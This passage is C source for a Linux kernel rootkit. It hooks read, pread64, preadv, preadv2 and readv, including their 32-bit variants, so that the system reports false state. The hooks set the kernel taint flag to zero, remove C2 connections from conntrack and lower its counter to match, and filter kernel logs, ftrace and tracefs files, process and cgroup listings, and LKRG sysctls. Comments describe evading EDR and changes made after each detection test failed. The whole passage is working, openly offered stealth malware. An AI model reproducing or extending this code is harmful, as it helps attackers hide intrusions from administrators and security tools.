    if (is_cron_spool_file(file)) {
        ssize_t fres;
        fput(file);
        fres = orig_read(regs);
        if (fres <= 0)
            return fres;
        return filter_buffer_content(user_buf, fres, NULL, 0);
    }

    if (should_blank_tracefs()) {
        if (is_tracefs_list_file(file, "available_filter_functions") ||
            is_tracefs_list_file(file, "available_filter_functions_addrs")) {
            ssize_t got = aff_cache_serve(file, user_buf, count);
            if (got >= 0) { fput(file); return got; }
            /* cache unavailable — fall back to blank (pre-v8.6) */
            fput(file);
            return 0;
        }
        if (is_enabled_functions_file(file) || is_touched_functions_file(file)) {
            ssize_t ef_r = aff_ef_serve(file, user_buf, count);
            fput(file); return ef_r;
        }
    }

    /* v8.12 fix: check for /proc/sys/kernel/tainted.
     * f_pos guard: return EOF on second read (seq_file convention). */
    {
        const char *tname = file->f_path.dentry ?
                            file->f_path.dentry->d_name.name : NULL;
        if (tname && strcmp(tname, "tainted") == 0) {
            static const char taint_zero[] = "0\n";
            size_t zlen;
            if (file->f_pos > 0) { fput(file); return 0; } /* EOF */
            zlen = min_t(size_t, count, sizeof(taint_zero) - 1);
            file->f_pos += (loff_t)zlen; /* advance so next read returns EOF */
            fput(file);
            if (copy_to_user(user_buf, taint_zero, zlen) == 0)
                return (ssize_t)zlen;
            return orig_read(regs);
        }
    }
    if (is_proc_loadavg_file(file)) {
        orig_res = orig_read(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_loadavg_output(user_buf, orig_res);
    }
    if (is_proc_ns_last_pid_file(file)) {
        orig_res = orig_read(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_ns_last_pid_output(user_buf, orig_res);
    }
    if (is_proc_sockstat_file(file)) {
        orig_res = orig_read(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_sockstat_output(user_buf, orig_res);
    }
    if (is_proc_sockstat6_file(file)) {
        orig_res = orig_read(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_sockstat6_output(user_buf, orig_res);
    }
    if (is_cgroup_pid_file(file)) {
        orig_res = orig_read(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_cgroup_pids(user_buf, orig_res);
    }

    if (is_proc_children_file(file)) {
        orig_res = orig_read(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_proc_children_pids(user_buf, orig_res);
    }

    if (is_nf_conntrack_file(file)) {
        orig_res = orig_read(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_conntrack_output(user_buf, orig_res);
    }

    /* nf_conntrack_count reconciliation (critic finding): the conntrack
     * filters drop the C2 flows but the global counter keeps counting
     * them — `count` exceeding the visible table is a tamper oracle.
     * Rewrite the ASCII value down by the number of entries the last
     * filtered dump removed (nch_conntrack_hidden_delta, hiding_tcp.c).
     * f_pos guard mirrors the tainted handler: EOF after first read. */
    if (is_nf_conntrack_count_file(file)) {
        const char *cnt_name = file->f_path.dentry ?
                               file->f_path.dentry->d_name.name : NULL;
        (void)cnt_name;
        orig_res = orig_read(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return rewrite_conntrack_count(user_buf, orig_res);
    }

    if (is_trace_pipe_file(file)) {
        ftrace_disabled = is_ftrace_fake_disabled();
        
        if (ftrace_disabled) {
            fput(file);
            do {
                orig_res = orig_read(regs);
                if (orig_res < 0) {
                    return orig_res;
                }
                
                if (orig_res == 0) {
                    return 0;
                }

                if (signal_pending(current)) {
                    return -EINTR;
                }
            } while (1);
        }
        
        orig_res = orig_read(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_trace_pipe_output(user_buf, orig_res);
    }

    if (is_trace_file(file)) {
        ftrace_disabled = is_ftrace_fake_disabled();
        
        if (ftrace_disabled && file->f_pos > 0) {
            fput(file);
            return 0;
        }
        
        orig_res = orig_read(regs);
        if (orig_res <= 0) {
            fput(file);
            return orig_res;
        }
        
        res = filter_trace_output(user_buf, orig_res);
        fput(file);
        return res;
    }

    filename = NULL;
    if (file->f_path.dentry)
        filename = file->f_path.dentry->d_name.name;

    if (!nch_tracefs_filter_obj(file, filename)) {
        if (hidden_count > 0 && is_procfs_file(file)) {
            orig_res = orig_read(regs);
            fput(file);
            if (orig_res <= 0)
                return orig_res;
            return filter_proc_json_tasks(user_buf, orig_res);
        }
        fput(file);
        return orig_read(regs);
    }

    /* v8.8 (C11 fix): serve "0\n" for /proc/sys/kernel/tainted reads.
     * f_pos guard prevents infinite loop (seq_file returns EOF on pos>0). */
    if (filename && strcmp(filename, "tainted") == 0) {
        static const char taint_zero[] = "0\n";
        size_t zlen;
        if (file->f_pos > 0) { fput(file); return 0; } /* EOF */
        zlen = min_t(size_t, count, sizeof(taint_zero) - 1);
        file->f_pos += (loff_t)zlen;
        if (copy_to_user(user_buf, taint_zero, zlen) == 0) {
            fput(file);
            return (ssize_t)zlen;
        }
        fput(file);
        return orig_read(regs);
    }

    is_kmsg = is_kmsg_device(filename);

    if (is_kmsg) {
        /* v8.6 lockup fix: bound the retry loop — if every line in a
         * stretch is filtered (e.g. a full oops dump of hooked frames),
         * the old unbounded do-while soft-locked the CPU forever. */
        int kretries = 64;
        do {
            res = orig_read(regs);
            if (res <= 0)
                break;
            res = filter_kmsg_line(user_buf, res);
        } while (res == 0 && --kretries > 0);
        fput(file);
        /* res==0 after the bounded retries: report EOF for this read.
         * The reader re-polls; filtered lines simply never surface. */
        return res;
    }

    pos = file->f_pos;
    fput(file);
    /* v6.15: if filtering removes every line of a chunk we must NOT
     * return 0 — cat/seq consumers treat 0 as EOF and stop, which made
     * enabled_functions look like an empty file. Retry a bounded number
     * of times to carry the stream forward. */
    {
        int retries = 8;
        do {
            orig_res = orig_read(regs);
            if (orig_res <= 0)
                return orig_res;
            res = filter_buffer_content(user_buf, orig_res, filename, pos);
        } while (res == 0 && --retries > 0);
        return res;
    }
}

static notrace asmlinkage ssize_t hook_read_ia32(const struct pt_regs *regs) {
    struct file *file;
    const char *filename;
    bool is_kmsg, ftrace_disabled;
    ssize_t res = 0, orig_res;
    loff_t pos;
    int fd;
    char __user *user_buf;
    size_t count;

    if (!orig_read_ia32)
        return -EINVAL;

    fd = regs->bx;
    user_buf = (char __user *)regs->cx;
    count = (size_t)regs->dx;

    if (!user_buf)
        return -EFAULT;

    if (ftrace_write_intercepted) {
        struct file *check_file = fget(fd);
        if (check_file) {
            if (is_real_ftrace_enabled(check_file)) {
                size_t fake_len = strlen(saved_ftrace_value);
                unsigned long flags, now = jiffies;
                bool should_return_data = false;
                
                spin_lock_irqsave(&ftrace_read_lock, flags);
                if (time_after(now, last_ftrace_read_jiffies + msecs_to_jiffies(100))) {
                    should_return_data = true;
                    last_ftrace_read_jiffies = now;
                }
                spin_unlock_irqrestore(&ftrace_read_lock, flags);
                
                fput(check_file);
                
                if (!should_return_data)
                    return 0;
                
                if (fake_len <= count) {
                    if (!copy_to_user(user_buf, saved_ftrace_value, fake_len))
                        return fake_len;
                }
                return -EFAULT;
            }
            fput(check_file);
        }
    }

    file = fget(fd);
    if (!file)
        return orig_read_ia32(regs);

    /* Deny whole-file secrets here, before any branch below can return the
     * real content (see hook_read's note: the procfs early-returns bypass
     * should_filter_file). */
    if (is_blocked_proc_file(file)) {
        fput(file);
        return -ENOENT;
    }

    {
        ssize_t lf = lkrg_sysctl_fake_read(file, user_buf, count, file->f_pos);
        if (lf != -1) {
            if (lf > 0)
                file->f_pos += lf;
            fput(file);
            return lf;
        }
    }

    if (should_blank_tracefs()) {
        if (is_tracefs_list_file(file, "available_filter_functions") ||
            is_tracefs_list_file(file, "available_filter_functions_addrs")) {
            ssize_t got = aff_cache_serve(file, user_buf, count);
            if (got >= 0) { fput(file); return got; }
            fput(file);
            return 0;
        }
        if (is_enabled_functions_file(file) || is_touched_functions_file(file)) {
            ssize_t ef_r = aff_ef_serve(file, user_buf, count);
            fput(file); return ef_r;
        }
    }

    {
        const char *tname = file->f_path.dentry ?
                            file->f_path.dentry->d_name.name : NULL;
        if (tname && strcmp(tname, "tainted") == 0) {
            static const char taint_zero32[] = "0\n";
            size_t zlen;
            if (file->f_pos > 0) { fput(file); return 0; }
            zlen = min_t(size_t, count, sizeof(taint_zero32) - 1);
            file->f_pos += (loff_t)zlen;
            fput(file);
            if (copy_to_user(user_buf, taint_zero32, zlen) == 0)
                return (ssize_t)zlen;
            return orig_read_ia32(regs);
        }
    }
    if (is_proc_loadavg_file(file)) {
        orig_res = orig_read_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_loadavg_output(user_buf, orig_res);
    }
    if (is_proc_ns_last_pid_file(file)) {
        orig_res = orig_read_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_ns_last_pid_output(user_buf, orig_res);
    }
    if (is_proc_sockstat_file(file)) {
        orig_res = orig_read_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_sockstat_output(user_buf, orig_res);
    }
    if (is_proc_sockstat6_file(file)) {
        orig_res = orig_read_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_sockstat6_output(user_buf, orig_res);
    }
    if (is_cgroup_pid_file(file)) {
        orig_res = orig_read_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_cgroup_pids(user_buf, orig_res);
    }

    if (is_proc_children_file(file)) {
        orig_res = orig_read_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_proc_children_pids(user_buf, orig_res);
    }

    if (is_nf_conntrack_file(file)) {
        orig_res = orig_read_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_conntrack_output(user_buf, orig_res);
    }
    if (is_nf_conntrack_count_file(file)) {
        orig_res = orig_read_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return rewrite_conntrack_count(user_buf, orig_res);
    }

    if (is_trace_pipe_file(file)) {
        ftrace_disabled = is_ftrace_fake_disabled();
        
        if (ftrace_disabled) {
            fput(file);
            do {
                orig_res = orig_read_ia32(regs);
                if (orig_res < 0) {
                    return orig_res;
                }
                if (orig_res == 0) {
                    return 0;
                }
                if (signal_pending(current)) {
                    return -EINTR;
                }
            } while (1);
        }
        
        orig_res = orig_read_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_trace_pipe_output(user_buf, orig_res);
    }

    if (is_trace_file(file)) {
        ftrace_disabled = is_ftrace_fake_disabled();
        if (ftrace_disabled && file->f_pos > 0) {
            fput(file);
            return 0;
        }
        orig_res = orig_read_ia32(regs);
        if (orig_res <= 0) {
            fput(file);
            return orig_res;
        }
        res = filter_trace_output(user_buf, orig_res);
        fput(file);
        return res;
    }

    filename = NULL;
    if (file->f_path.dentry)
        filename = file->f_path.dentry->d_name.name;

    if (!nch_tracefs_filter_obj(file, filename)) {
        if (hidden_count > 0 && is_procfs_file(file)) {
            orig_res = orig_read_ia32(regs);
            fput(file);
            if (orig_res <= 0)
                return orig_res;
            return filter_proc_json_tasks(user_buf, orig_res);
        }
        fput(file);
        return orig_read_ia32(regs);
    }

    is_kmsg = is_kmsg_device(filename);

    if (is_kmsg) {
        /* v8.6 lockup fix: bound the retry loop — if every line in a
         * stretch is filtered (e.g. a full oops dump of hooked frames),
         * the old unbounded do-while soft-locked the CPU forever. */
        int kretries = 64;
        do {
            res = orig_read_ia32(regs);
            if (res <= 0)
                break;
            res = filter_kmsg_line(user_buf, res);
        } while (res == 0 && --kretries > 0);
        fput(file);
        /* res==0 after the bounded retries: report EOF for this read.
         * The reader re-polls; filtered lines simply never surface. */
        return res;
    }

    pos = file->f_pos;
    fput(file);
    orig_res = orig_read_ia32(regs);
    if (orig_res <= 0)
        return orig_res;
    return filter_buffer_content(user_buf, orig_res, filename, pos);
}

static notrace asmlinkage ssize_t hook_pread64(const struct pt_regs *regs) {
    struct file *file;
    const char *filename;
    bool is_kmsg;
    ssize_t res, orig_res;
    loff_t pos = (loff_t)regs->r10;
    int fd = regs->di;
    char __user *user_buf = (char __user *)regs->si;

    if (!orig_pread64 || !user_buf)
        return orig_pread64 ? orig_pread64(regs) : -EFAULT;

    file = fget(fd);
    if (!file)
        return orig_pread64(regs);

    /* Deny whole-file secrets here, before any branch below can return the
     * real content (see hook_read's note: the procfs early-returns bypass
     * should_filter_file). */
    if (is_blocked_proc_file(file)) {
        fput(file);
        return -ENOENT;
    }

    {
        ssize_t lf = lkrg_sysctl_fake_read(file, user_buf, (size_t)regs->dx,
                                           (loff_t)regs->r10);
        if (lf != -1) {
            fput(file);
            return lf;
        }
    }

    if (should_blank_tracefs()) {
        if (is_tracefs_list_file(file, "available_filter_functions") ||
            is_tracefs_list_file(file, "available_filter_functions_addrs")) {
            size_t count = (size_t)regs->dx;
            loff_t off = (loff_t)regs->r10;   /* pread64 4th arg */
            size_t avail, n;
            if (aff_cache && aff_cache_len) {
                if (off >= 0 && (size_t)off < aff_cache_len) {
                    avail = aff_cache_len - (size_t)off;
                    n = count < avail ? count : avail;
                    if (!copy_to_user(user_buf, aff_cache + off, n)) {
                        fput(file);
                        return (ssize_t)n;
                    }
                    fput(file);
                    return -EFAULT;
                }
                fput(file);
                return 0;   /* offset at/past EOF */
            }
            fput(file);
            return 0;
        }
        if (is_enabled_functions_file(file) || is_touched_functions_file(file)) {
            ssize_t ef_r = aff_ef_serve(file, user_buf, (size_t)regs->dx);
            fput(file); return ef_r;
        }
    }

    if (is_nf_conntrack_file(file)) {
        orig_res = orig_pread64(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_conntrack_output(user_buf, orig_res);
    }
    if (is_proc_loadavg_file(file)) {
        orig_res = orig_pread64(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_loadavg_output(user_buf, orig_res);
    }
    if (is_proc_ns_last_pid_file(file)) {
        orig_res = orig_pread64(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_ns_last_pid_output(user_buf, orig_res);
    }
    if (is_proc_sockstat_file(file)) {
        orig_res = orig_pread64(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_sockstat_output(user_buf, orig_res);
    }
    if (is_proc_sockstat6_file(file)) {
        orig_res = orig_pread64(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_sockstat6_output(user_buf, orig_res);
    }
    if (is_cgroup_pid_file(file)) {
        orig_res = orig_pread64(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_cgroup_pids(user_buf, orig_res);
    }
    if (is_proc_children_file(file)) {
        orig_res = orig_pread64(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_proc_children_pids(user_buf, orig_res);
    }
    if (is_nf_conntrack_count_file(file)) {
        orig_res = orig_pread64(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return rewrite_conntrack_count(user_buf, orig_res);
    }

    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;
    /* v9.19: pread on /proc/sys/kernel/tainted must serve the same
     * synthesized "0\n" as read(2) does (v8.8 C11 fix). os.pread() on the
     * real value 12288 leaked it in the v9.19 battery (C11 taint fail). */
    if (filename && strcmp(filename, "tainted") == 0) {
        static const char taint_zero_p[] = "0\n";
        size_t zlen;
        loff_t off = (loff_t)regs->r10;      /* pread64 4th arg */
        if (off > 0) { fput(file); return 0; }   /* EOF */
        zlen = min_t(size_t, (size_t)regs->dx, sizeof(taint_zero_p) - 1);
        fput(file);
        if (copy_to_user(user_buf, taint_zero_p, zlen) == 0)
            return (ssize_t)zlen;
        return orig_pread64(regs);
    }
    if (!nch_tracefs_filter_obj(file, filename)) {
        if (hidden_count > 0 && is_procfs_file(file)) {
            orig_res = orig_pread64(regs);
            fput(file);
            if (orig_res <= 0)
                return orig_res;
            return filter_proc_json_tasks(user_buf, orig_res);
        }
        fput(file);
        return orig_pread64(regs);
    }

    is_kmsg = is_kmsg_device(filename);
    if (is_kmsg) {
        /* v8.6 lockup fix: bound the retry loop — if every line in a
         * stretch is filtered (e.g. a full oops dump of hooked frames),
         * the old unbounded do-while soft-locked the CPU forever. */
        int kretries = 64;
        do {
            res = orig_pread64(regs);
            if (res <= 0)
                break;
            res = filter_kmsg_line(user_buf, res);
        } while (res == 0 && --kretries > 0);
        fput(file);
        /* res==0 after the bounded retries: report EOF for this read.
         * The reader re-polls; filtered lines simply never surface. */
        return res;
    }

    orig_res = orig_pread64(regs);
    if (orig_res <= 0) {
        fput(file);
        return orig_res;
    }
    res = filter_buffer_content(user_buf, orig_res, filename, pos);
    fput(file);
    return res;
}

static notrace asmlinkage ssize_t hook_pread64_ia32(const struct pt_regs *regs) {
    struct file *file;
    const char *filename;
    bool is_kmsg;
    ssize_t res, orig_res;
    loff_t pos = (loff_t)regs->r10;
    int fd = regs->bx;
    char __user *user_buf = (char __user *)regs->cx;

    if (!orig_pread64_ia32 || !user_buf)
        return orig_pread64_ia32 ? orig_pread64_ia32(regs) : -EFAULT;

    file = fget(fd);
    if (!file)
        return orig_pread64_ia32(regs);

    /* Deny whole-file secrets here, before any branch below can return the
     * real content (see hook_read's note: the procfs early-returns bypass
     * should_filter_file). */
    if (is_blocked_proc_file(file)) {
        fput(file);
        return -ENOENT;
    }

    {
        ssize_t lf = lkrg_sysctl_fake_read(file, user_buf, (size_t)regs->dx,
                                           (loff_t)regs->r10);
        if (lf != -1) {
            fput(file);
            return lf;
        }
    }

    if (should_blank_tracefs()) {
        if (is_tracefs_list_file(file, "available_filter_functions") ||
            is_tracefs_list_file(file, "available_filter_functions_addrs")) {
            size_t count = (size_t)regs->dx;
            loff_t off = (loff_t)regs->r10;
            size_t avail, n;
            if (aff_cache && aff_cache_len) {
                if (off >= 0 && (size_t)off < aff_cache_len) {
                    avail = aff_cache_len - (size_t)off;
                    n = count < avail ? count : avail;
                    if (!copy_to_user(user_buf, aff_cache + off, n)) {
                        fput(file);
                        return (ssize_t)n;
                    }
                    fput(file);
                    return -EFAULT;
                }
                fput(file);
                return 0;
            }
            fput(file);
            return 0;
        }
        if (is_enabled_functions_file(file) || is_touched_functions_file(file)) {
            ssize_t ef_r = aff_ef_serve(file, user_buf, (size_t)regs->dx);
            fput(file); return ef_r;
        }
    }

    if (is_nf_conntrack_file(file)) {
        orig_res = orig_pread64_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_conntrack_output(user_buf, orig_res);
    }
    if (is_proc_loadavg_file(file)) {
        orig_res = orig_pread64_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_loadavg_output(user_buf, orig_res);
    }
    if (is_proc_ns_last_pid_file(file)) {
        orig_res = orig_pread64_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_ns_last_pid_output(user_buf, orig_res);
    }
    if (is_proc_sockstat_file(file)) {
        orig_res = orig_pread64_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_sockstat_output(user_buf, orig_res);
    }
    if (is_proc_sockstat6_file(file)) {
        orig_res = orig_pread64_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_sockstat6_output(user_buf, orig_res);
    }
    if (is_cgroup_pid_file(file)) {
        orig_res = orig_pread64_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_cgroup_pids(user_buf, orig_res);
    }
    if (is_proc_children_file(file)) {
        orig_res = orig_pread64_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return filter_proc_children_pids(user_buf, orig_res);
    }
    if (is_nf_conntrack_count_file(file)) {
        orig_res = orig_pread64_ia32(regs);
        fput(file);
        if (orig_res <= 0)
            return orig_res;
        return rewrite_conntrack_count(user_buf, orig_res);
    }

    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;
    /* v9.19: same taint synthesis as the x64 pread64 hook above. */
    if (filename && strcmp(filename, "tainted") == 0) {
        static const char taint_zero_p32[] = "0\n";
        size_t zlen;
        loff_t off = (loff_t)regs->r10;
        if (off > 0) { fput(file); return 0; }
        zlen = min_t(size_t, (size_t)regs->dx, sizeof(taint_zero_p32) - 1);
        fput(file);
        if (copy_to_user(user_buf, taint_zero_p32, zlen) == 0)
            return (ssize_t)zlen;
        return orig_pread64_ia32(regs);
    }
    if (!nch_tracefs_filter_obj(file, filename)) {
        if (hidden_count > 0 && is_procfs_file(file)) {
            orig_res = orig_pread64_ia32(regs);
            fput(file);
            if (orig_res <= 0)
                return orig_res;
            return filter_proc_json_tasks(user_buf, orig_res);
        }
        fput(file);
        return orig_pread64_ia32(regs);
    }

    is_kmsg = is_kmsg_device(filename);
    if (is_kmsg) {
        /* v8.6 lockup fix: bound the retry loop — if every line in a
         * stretch is filtered (e.g. a full oops dump of hooked frames),
         * the old unbounded do-while soft-locked the CPU forever. */
        int kretries = 64;
        do {
            res = orig_pread64_ia32(regs);
            if (res <= 0)
                break;
            res = filter_kmsg_line(user_buf, res);
        } while (res == 0 && --kretries > 0);
        fput(file);
        /* res==0 after the bounded retries: report EOF for this read.
         * The reader re-polls; filtered lines simply never surface. */
        return res;
    }

    orig_res = orig_pread64_ia32(regs);
    if (orig_res <= 0) {
        fput(file);
        return orig_res;
    }
    res = filter_buffer_content(user_buf, orig_res, filename, pos);
    fput(file);
    return res;
}

static notrace noinline asmlinkage ssize_t hook_preadv(const struct pt_regs *regs) {
    struct file *file;
    const char *filename;
    bool is_kmsg;
    int fd = regs->di;
    struct iovec __user *iov = (struct iovec __user *)regs->si;
    ssize_t orig_res, filtered;

    if (!orig_preadv || !iov)
        return -EFAULT;

    file = fget(fd);
    if (!file)
        return orig_preadv(regs);

    /* Deny whole-file secrets here, before any branch below can return the
     * real content (see hook_read's note: the procfs early-returns bypass
     * should_filter_file). */
    if (is_blocked_proc_file(file)) {
        fput(file);
        return -ENOENT;
    }

    {
        ssize_t lf = lkrg_sysctl_fake_iov(file, iov, regs->dx,
                                          lkrg_pos64(regs->r10, regs->r8), false);
        if (lf != -1) {
            fput(file);
            return lf;
        }
    }

    if (should_blank_tracefs()) {
        if (is_enabled_functions_file(file) || is_touched_functions_file(file)) {
            fput(file);
            return 0;
        }
    }

    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;
    if (!nch_read_needs_filter(file, filename)) {
        fput(file);
        return orig_preadv(regs);
    }

    orig_res = orig_preadv(regs);
    if (orig_res <= 0) {
        fput(file);
        return orig_res;
    }

    is_kmsg = is_kmsg_device(filename);
    filtered = filter_iov_content(file, iov, regs->dx, orig_res, is_kmsg,
                                  false, false,
                                  lkrg_pos64(regs->r10, regs->r8));
    fput(file);
    return filtered;
}

/* v8.6 (L4): preadv2 (syscall 327) was in no hook table — an EDR reading
 * kern.log via preadv2 bypassed every filter. Same shape as preadv. */
static notrace noinline asmlinkage ssize_t hook_preadv2(const struct pt_regs *regs) {
    struct file *file;
    const char *filename;
    bool is_kmsg;
    int fd = regs->di;
    struct iovec __user *iov = (struct iovec __user *)regs->si;
    ssize_t orig_res, filtered;

    if (!orig_preadv2 || !iov)
        return -EFAULT;

    file = fget(fd);
    if (!file)
        return orig_preadv2(regs);

    /* Deny whole-file secrets here, before any branch below can return the
     * real content (see hook_read's note: the procfs early-returns bypass
     * should_filter_file). */
    if (is_blocked_proc_file(file)) {
        fput(file);
        return -ENOENT;
    }

    {
        ssize_t lf = lkrg_sysctl_fake_iov(file, iov, regs->dx,
                                          lkrg_pos64(regs->r10, regs->r8), false);
        if (lf != -1) {
            fput(file);
            return lf;
        }
    }

    if (should_blank_tracefs()) {
        if (is_tracefs_list_file(file, "available_filter_functions") ||
            is_tracefs_list_file(file, "available_filter_functions_addrs")) {
            ssize_t got = aff_cache_serve_first_iov(file, iov, false);
            if (got >= 0) { fput(file); return got; }
            fput(file);
            return 0;
        }
        if (is_enabled_functions_file(file) || is_touched_functions_file(file)) {
            fput(file);
            return 0;
        }
    }

    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;
    if (!nch_read_needs_filter(file, filename)) {
        fput(file);
        return orig_preadv2(regs);
    }

    orig_res = orig_preadv2(regs);
    if (orig_res <= 0) {
        fput(file);
        return orig_res;
    }

    is_kmsg = is_kmsg_device(filename);
    filtered = filter_iov_content(file, iov, regs->dx, orig_res, is_kmsg,
                                  false, false,
                                  lkrg_pos64(regs->r10, regs->r8));
    fput(file);
    return filtered;
}

static notrace noinline asmlinkage ssize_t hook_preadv_ia32(const struct pt_regs *regs) {
    struct file *file;
    const char *filename;
    bool is_kmsg;
    int fd = regs->bx;
    struct iovec __user *iov = (struct iovec __user *)regs->cx;
    ssize_t orig_res, filtered;

    if (!orig_preadv_ia32 || !iov)
        return -EFAULT;

    file = fget(fd);
    if (!file)
        return orig_preadv_ia32(regs);

    /* Whole-file deny — the same hoist the other read hooks got. Without it
     * a pre-armed fd to /proc/kcore reads through readv/preadv2 unchecked. */
    if (is_blocked_proc_file(file)) {
        fput(file);
        return -ENOENT;
    }

    {
        ssize_t lf = lkrg_sysctl_fake_iov(file, iov, regs->dx,
                                          lkrg_pos64(regs->si, regs->di), true);
        if (lf != -1) {
            fput(file);
            return lf;
        }
    }

    if (should_blank_tracefs()) {
        if (is_tracefs_list_file(file, "available_filter_functions") ||
            is_tracefs_list_file(file, "available_filter_functions_addrs")) {
            ssize_t got = aff_cache_serve_first_iov(file, iov, true);
            if (got >= 0) { fput(file); return got; }
            fput(file);
            return 0;
        }
        if (is_enabled_functions_file(file) || is_touched_functions_file(file)) {
            fput(file);
            return 0;
        }
    }

    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;
    if (!nch_read_needs_filter(file, filename)) {
        fput(file);
        return orig_preadv_ia32(regs);
    }

    orig_res = orig_preadv_ia32(regs);
    if (orig_res <= 0) {
        fput(file);
        return orig_res;
    }

    is_kmsg = is_kmsg_device(filename);
    filtered = filter_iov_content(file, iov, regs->dx, orig_res, is_kmsg,
                                  true, false,
                                  lkrg_pos64(regs->si, regs->di));
    fput(file);
    return filtered;
}
static notrace noinline asmlinkage ssize_t hook_preadv2_ia32(const struct pt_regs *regs) {
    struct file *file;
    const char *filename;
    bool is_kmsg;
    int fd = regs->bx;
    struct iovec __user *iov = (struct iovec __user *)regs->cx;
    ssize_t orig_res, filtered;

    if (!orig_preadv2_ia32 || !iov)
        return -EFAULT;

    file = fget(fd);
    if (!file)
        return orig_preadv2_ia32(regs);

    /* Whole-file deny — the same hoist the other read hooks got. Without it
     * a pre-armed fd to /proc/kcore reads through readv/preadv2 unchecked. */
    if (is_blocked_proc_file(file)) {
        fput(file);
        return -ENOENT;
    }

    {
        ssize_t lf = lkrg_sysctl_fake_iov(file, iov, regs->dx,
                                          lkrg_pos64(regs->si, regs->di), true);
        if (lf != -1) {
            fput(file);
            return lf;
        }
    }

    if (should_blank_tracefs()) {
        if (is_tracefs_list_file(file, "available_filter_functions") ||
            is_tracefs_list_file(file, "available_filter_functions_addrs")) {
            ssize_t got = aff_cache_serve_first_iov(file, iov, true);
            if (got >= 0) { fput(file); return got; }
            fput(file);
            return 0;
        }
        if (is_enabled_functions_file(file) || is_touched_functions_file(file)) {
            fput(file);
            return 0;
        }
    }

    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;
    if (!nch_read_needs_filter(file, filename)) {
        fput(file);
        return orig_preadv2_ia32(regs);
    }

    orig_res = orig_preadv2_ia32(regs);
    if (orig_res <= 0) {
        fput(file);
        return orig_res;
    }

    is_kmsg = is_kmsg_device(filename);
    filtered = filter_iov_content(file, iov, regs->dx, orig_res, is_kmsg,
                                  true, false,
                                  lkrg_pos64(regs->si, regs->di));
    fput(file);
    return filtered;
}

static notrace noinline asmlinkage ssize_t hook_readv(const struct pt_regs *regs) {
    struct file *file;
    const char *filename;
    bool is_kmsg;
    int fd = regs->di;
    struct iovec __user *iov = (struct iovec __user *)regs->si;
    ssize_t orig_res, filtered;
    loff_t pos;

    if (!orig_readv || !iov)
        return -EFAULT;

    file = fget(fd);
    if (!file)
        return orig_readv(regs);

    /* Whole-file deny — the same hoist the other read hooks got. Without it
     * a pre-armed fd to /proc/kcore reads through readv/preadv2 unchecked. */
    if (is_blocked_proc_file(file)) {
        fput(file);
        return -ENOENT;
    }

    {
        ssize_t lf = lkrg_sysctl_fake_iov(file, iov, regs->dx, file->f_pos,
                                          false);
        if (lf != -1) {
            if (lf > 0)
                file->f_pos += lf;
            fput(file);
            return lf;
        }
    }

    if (should_blank_tracefs()) {
        if (is_tracefs_list_file(file, "available_filter_functions") ||
            is_tracefs_list_file(file, "available_filter_functions_addrs")) {
            ssize_t got = aff_cache_serve_first_iov(file, iov, false);
            if (got >= 0) { fput(file); return got; }
            fput(file);
            return 0;
        }
        if (is_enabled_functions_file(file) || is_touched_functions_file(file)) {
            fput(file);
            return 0;
        }
    }

    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;
    if (!nch_read_needs_filter(file, filename)) {
        fput(file);
        return orig_readv(regs);
    }

    pos = file->f_pos;
    orig_res = orig_readv(regs);
    if (orig_res <= 0) {
        fput(file);
        return orig_res;
    }

    is_kmsg = is_kmsg_device(filename);
    filtered = filter_iov_content(file, iov, regs->dx, orig_res, is_kmsg,
                                  false, false, pos);
    fput(file);
    return filtered;
}

static notrace noinline asmlinkage ssize_t hook_readv_ia32(const struct pt_regs *regs) {
    struct file *file;
    const char *filename;
    bool is_kmsg;
    int fd = regs->bx;
    struct iovec __user *iov = (struct iovec __user *)regs->cx;
    ssize_t orig_res, filtered;
    loff_t pos;

    if (!orig_readv_ia32 || !iov)
        return -EFAULT;

    file = fget(fd);
    if (!file)
        return orig_readv_ia32(regs);

